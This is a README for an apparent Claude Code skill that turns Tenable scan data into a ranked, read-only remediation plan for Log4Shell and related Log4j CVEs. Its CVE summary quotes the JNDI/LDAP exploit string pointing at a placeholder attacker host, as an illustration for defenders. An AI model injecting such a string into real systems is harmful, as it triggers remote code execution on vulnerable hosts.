# Log4Shell Tenable Skill

- CVE-2021-44228, "Log4Shell", is an unauthenticated remote code execution flaw in Apache Log4j 2, versions 2.0-beta9 through 2.14.1, where a logged string such as `${jndi:ldap://attacker/…}` makes the library fetch and run a remote payload through JNDI and LDAP.
- CVE-2021-45046 is a denial of service and possible code execution flaw that survives the first fix, in 2.0 through 2.15.0 when a non-default Context Lookup is configured.
- CVE-2021-45105 is a recursion-based denial of service in 2.0-beta9 through 2.16.0, and CVE-2021-44832 is a code execution flaw that needs configuration rights, so a host is only clear of the family at 2.17.1, 2.12.4 or 2.3.2.
- CVE-2021-4104 affects Log4j 1.2 only when the non-default JMSAppender is configured, and Apache will not patch that end-of-life branch.
- Log4Shell was disclosed on 2021-12-10, with proof-of-concept code published a day earlier.
- A single logged request is enough: no credentials, no user interaction, and code execution on the host that runs the application.
- The impact ceiling is code execution on that host, with a denial of service from the follow-on flaws.

A Claude Code skill that turns your own Tenable data into a ranked exposure plan for Log4Shell (CVE-2021-44228, CVE-2021-45046, CVE-2021-45105, CVE-2021-44832, CVE-2021-4104). It pulls findings through the [Tenable Hexa AI MCP](https://docs.tenable.com/vulnerability-management/Content/getting-started/hexa-AI-MCP.htm), checks each install against the fixed releases, and writes a ranked fix list with an owner and a next step for every host. Hosts it can't verify are listed separately, with the reason.

The CVEs, fixed releases, mitigations and exploitation status come from each component's [Tenable Research FAQ](https://www.tenable.com/blog/cve-2021-44228-cve-2021-45046-cve-2021-4104-frequently-asked-questions-about-log4shell), re-read on every run.

## What it does

1. Checks that the Tenable Hexa AI MCP tools are loaded. If they are missing, it prints the setup command and stops.
2. Re-reads each component's Tenable Research FAQ for the current CVEs, fixed releases, mitigations and exploitation status, then asks Tenable's plugin database for every plugin covering those CVEs (`faq.json`, `plugins.json`).
3. Reads install versions and paths from Tenable's detection plugins, plus CVE findings, context plugins and package findings for container and cloud assets, each through the kit's `collect` commands (`findings.jsonl`).
4. Adds context for each asset: whether it was scanned with working credentials, whether Scan for Unpatched Vulnerabilities was on, its AES and ACR, whether it is on an attack path, its operating system and its owner (`assets.json`, built by `collect assets` from the files beside it).
5. Runs `render.py`, which judges each install, ranks the hosts and writes the plan and reports.
6. Summarizes the run in the chat: counts, the top items with owner and action, unowned hosts, coverage gaps, credential follow-ups, exploitation status and mitigations.

The skill only reads data in Tenable. It never launches scans, creates tags or changes anything, and it never connects to a host.

## Plugins

| Plugin | Sensor | Name | Role |
|---|---|---|---|
| 156000 | nessus | Apache Log4j Installed (Linux / Unix) | detection |
| 156001 | nessus | Apache Log4j JAR Detection (Windows) | detection |
| 156002 | nessus | Apache Log4j < 2.15.0 Remote Code Execution (Windows) | vulnerable |
| 155999 | nessus | Apache Log4j < 2.15.0 Remote Code Execution (Nix) | vulnerable |
| 156057 | nessus | Apache Log4j 2.x < 2.16.0 RCE | vulnerable |
| 156183 | nessus | Apache Log4j 2.x < 2.17.0 DoS | vulnerable |
| 156327 | nessus | Apache Log4j 2.0 < 2.3.2 / 2.4 < 2.12.4 / 2.13 < 2.17.1 RCE | vulnerable |
| 156103 | nessus | Apache Log4j 1.2 JMSAppender Remote Code Execution (CVE-2021-4104) | vulnerable |

## Prerequisites

- **Claude Code.**
- **Tenable One Foundation or Advanced.** Hexa AI MCP must be turned on under Settings > Hexa AI, and your role must be Standard User or higher.
- **Tenable API keys**, generated under Settings > My Account > API Keys.
- **Credentialed scans.** An install's version can only be verified when Tenable scanned the host with working credentials (or with a Nessus Agent). Hosts without them are listed under Verify first.
- **Python 3.** The scripts use only the standard library.
- **Google Chrome or Chromium** for the PDF. Without either, the other files are still written and the PDF is skipped with a warning.

## Install

1. Add the Tenable Hexa AI MCP server to Claude Code, using your own keys:

   ```bash
   claude mcp add --transport http tenable https://cloud.tenable.com/mcp \
     --header "X-ApiKeys: accessKey=<ACCESS_KEY>;secretKey=<SECRET_KEY>"
   ```

2. Clone this repository into your Claude Code skills directory:

   ```bash
   git clone https://github.com/securibee/log4shell-tenable-skill ~/.claude/skills/log4shell-tenable
   ```

3. Restart Claude Code so it loads both the MCP server and the skill.

## Usage

Run `/log4shell-tenable`, or ask Claude something like "which of our assets are exposed to Log4Shell?".

The first run asks where to keep reports: a folder of your choice outside any git repo, `~/log4shell-tenable-reports` by default. The skill marks it with a `.log4shell-tenable-reports` file and works from there on later runs, so start Claude Code in that folder. To keep using a reports folder from an earlier version, pick it as the path.

A run takes a few minutes. Most of that is Hexa calls, which the skill paces, backing off and retrying on HTTP 429.

### Owner file

To put an owner against every host, give the skill a CSV from your CMDB or a spreadsheet. The first run asks for it and remembers the path in `config.json` in your reports folder (keys `owner_file` and `owner_tag_category`).

```csv
hostname,owner
web01.example.com,Platform Team
web02.example.com,Payments
```

- A column named `owner` is required, plus at least one of `asset_id`, `hostname`, `fqdn` or `ip`.
- Headers are not case-sensitive, matching ignores case, and a UTF-8 BOM (as Excel writes) is fine.
- Rows with a blank owner are ignored. When a host matches several rows, the first non-blank owner wins.
- The owner file wins over Tenable tags. Without one, the skill looks for an ownership-like tag category (Owner, Team, Business Unit), asks you to confirm it once, and remembers it. Hosts with neither show as unassigned; the skill never guesses an owner.

## Output

Each run writes to `<reports folder>/<YYYY-MM-DD-HHMM>/`:

| File | Contents |
|---|---|
| `exposure-plan.json` | The plan for people and agents: ranked items, hosts to verify first, the evidence behind each verdict, the components and their exploitation status, and the data sources used. Validated by `schemas/exposure-plan.schema.json`. |
| `report.html` | A self-contained page with the buckets by owner, the ranked table, per-host detail, Verify first, and the credential follow-up. It has a PDF button and needs no network access to view. |
| `report.pdf` | A US Letter landscape version. Page 1 is the summary. |
| `report.csv` | One row per install with every plan field. |
| `handoffs/auth-followup.txt` | Written when credentials failed: the hosts (asset ID, hostname, IP, failing plugin), for the Auth Failure Analyzer. |
| `findings.jsonl`, `assets.json`, `plugins.json`, `faq.json` | The Tenable data the plan was built from. |
| `asset-info.json`, `scores.json`, `signals.json`, `enumerated.json` | What the `collect` commands parsed on the way: asset identity, scores, presence signals and the assets each detection plugin enumerated. |

`render.py` prints `PLAN=<absolute path to exposure-plan.json>` as its last line, so a playbook or another agent can pick the plan up.

### Buckets

| Bucket | Meaning |
|---|---|
| Fix FIRST | Confirmed affected and internet-facing: a Web App Scanning finding or a public IP address. |
| Fix NEXT | Confirmed affected and serving requests. |
| Fix SOON | Confirmed affected, with no sign the install serves requests. |
| Verify first | Not yet confirmed either way. Each host has a next step. |

Within a bucket, hosts are ranked by attack path level (critical, then high), then by Tenable's ACR and AES. Each item carries an action and a fix target.

### Statuses

Each install gets one of these verdicts:

| Status | Meaning |
|---|---|
| Vulnerable | An affected version, with a fix available. |
| End of life | An affected release line that will get no fix. Upgrade off it. |
| No vendor fix | The vendor has published no fix yet. Mitigate and watch for one. |
| Mitigated (patch still required) | A mitigation is in place; the patch is still needed. |
| Unknown – verify | The data the skill read can't settle the install. The next step says why. |
| Conflicting evidence | Two sources disagree. |
| Likely patched | The evidence points to a fix but doesn't prove it. Listed under Verify first. |
| Patched | Positive evidence of the fix. |
| Not affected | Positive evidence the install is outside the affected range. |

Patched and Not affected always need positive evidence. An unknown input never counts as safe.

### Credential follow-up

When hosts were scanned without working credentials, the report and the chat summary say how many. For hosts where credentials were tried and failed, `handoffs/auth-followup.txt` lists them by failing plugin. The [Auth Failure Analyzer](https://exchange.tenable.com/skills/auth-failure-analyzer/) skill, listed on the CyberAgents Exchange, can find the cause. This skill only recommends it and never runs it.

## Re-render

You can re-render from a saved run folder without calling Tenable again:

```bash
python3 ~/.claude/skills/log4shell-tenable/render.py <run folder> [--owners <owner file>]
```

Without `--owners`, `render.py` uses the owner file remembered in `config.json` beside the run folder. If that file has moved, it stops and names it; pass `--owners` with the new path.

## Data flows

- **Tenable Hexa AI MCP** (`https://cloud.tenable.com/mcp`). The skill sends read-only queries with your API keys.
- **Your LLM provider.** As with any MCP server, the asset data Hexa returns passes through Claude Code to the model you use. The skill records which authentication plugins fired on a host, never their output.
- **tenable.com.** The skill fetches each component's Tenable Research FAQ and the public CVE plugin pages once per run.

- **No network access from `render.py`.** It writes local files and runs a local headless Chrome against them. The font, logo and images are embedded in the HTML. The report's links only open if you click them.

## Known limitations

- Whether a CVE finding on a host with dozens of jars should mark every install, or only the one the plugin named.
- Whether `log4j` as a package term is too broad: it also matches `log4j-api` and vendored copies that are not the runtime.
- Whether a mitigation is configured: not available from Tenable data.
- Cloud and container package findings: only partly available from Tenable data (package findings by name).
- **Credentials.** Hosts scanned without working credentials can't be verified; rescan with credentials.
- **Output length.** Each workbench call returns at most 10 outputs, and each output is cut at about 500 characters, so a host with many installs may show only the first ones; the report flags these hosts.
- **Unpatched-vulnerability scanning.** Turn on Scan for Unpatched Vulnerabilities in the scan policy so Tenable can report packages with no vendor fix.
- **Fixed findings are excluded.** Findings Tenable marks `FIXED` are left out of the report.

## Repository layout

```
SKILL.md                   skill instructions Claude Code loads
render.py                  run folder -> exposure-plan.json, report.html, report.pdf, report.csv, handoffs/
log4shell/rules.py            the component logic: COMPONENTS, parse_installs, judge
exposure_kit/              shared collection, assessment, ranking and rendering code
schemas/                   exposure-plan.schema.json
assets/                    report template, Tenable logo, Work Sans font and its licence
tests/                     unit tests: python3 -m unittest discover -s tests -t .
KIT_VERSION                the kit version this skill was built from (1.3.0)
```
